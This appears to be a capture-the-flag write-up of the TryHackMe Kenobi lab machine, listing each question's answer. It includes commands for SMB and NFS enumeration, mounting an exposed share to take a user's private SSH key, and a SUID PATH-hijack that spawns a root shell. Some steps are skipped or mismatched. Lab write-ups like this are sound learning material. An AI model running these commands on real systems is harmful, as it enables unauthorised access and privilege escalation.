# Kenobi

# Task 1 - Deploy the vulnerable machine
1. Scan the machine with nmap, how many ports are open?

```
7
```

# Enumerating Samba for shares

nmap -p 445 --script=smb-enum-shares.nse,smb-enum-users.nse 10.144.172.212
1. Using the nmap command above, how many shares have been found?

```
3
```

smbclient //10.144.172.212/anonymous
2. Once you're connected, list the files on the share. What is the file can you see?

```
log.txt
```

smbget -R smb://10.144.172.212/anonymous
3. What port is FTP running on?

```
21
```

nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount 10.144.172.212
4. What mount can we see?

```
/var
```

# Task 3 - Gain initial access with ProFtpd

1. What is the version?

```
1.3.5
```

2. How many exploits are there for the ProFTPd running?

```
4
```

3. We know that the FTP service is running as the Kenobi user (from the file on the share) and an ssh key is generated for that user. 

```
No Answer Needed
```

4. We knew that the /var directory was a mount we could see (task 2, question 4). So we've now moved Kenobi's private key to the /var/tmp directory.

```
No Answer Needed
```


mkdir /mnt/kenobiNFS
mount 10.144.172.212:/var /mnt/kenobiNFS
ls -la /mnt/kenobiNFS

5. We now have a network mount on our deployed machine! We can go to /var/tmp and get the private key then login to Kenobi's account.

cp nfls/tmp/id_rsa ~/tryhackme/Kenobi
ls -al
cat user.txt

```
d0b0***53b6caa----8391___9224899
```

# Task 4 - Privilege Escalation with Path Vairable Manipulation

NOTE: To search for files with the SUID bit set use the following command.
find / -perm -u=s -type f 2>/dev/null

1. What file looks particularly out of the ordinary?

````
/usr/bin/*
````

2. Run the binary, how many options appear?

```
3
````

3. What is the root flag (/root/root.txt)?

 rm curl 
 echo /bin/bash > curl
 chmod +x curl 
 /usr/bin/menu


````
177b***8562289f37---721____81f02
````
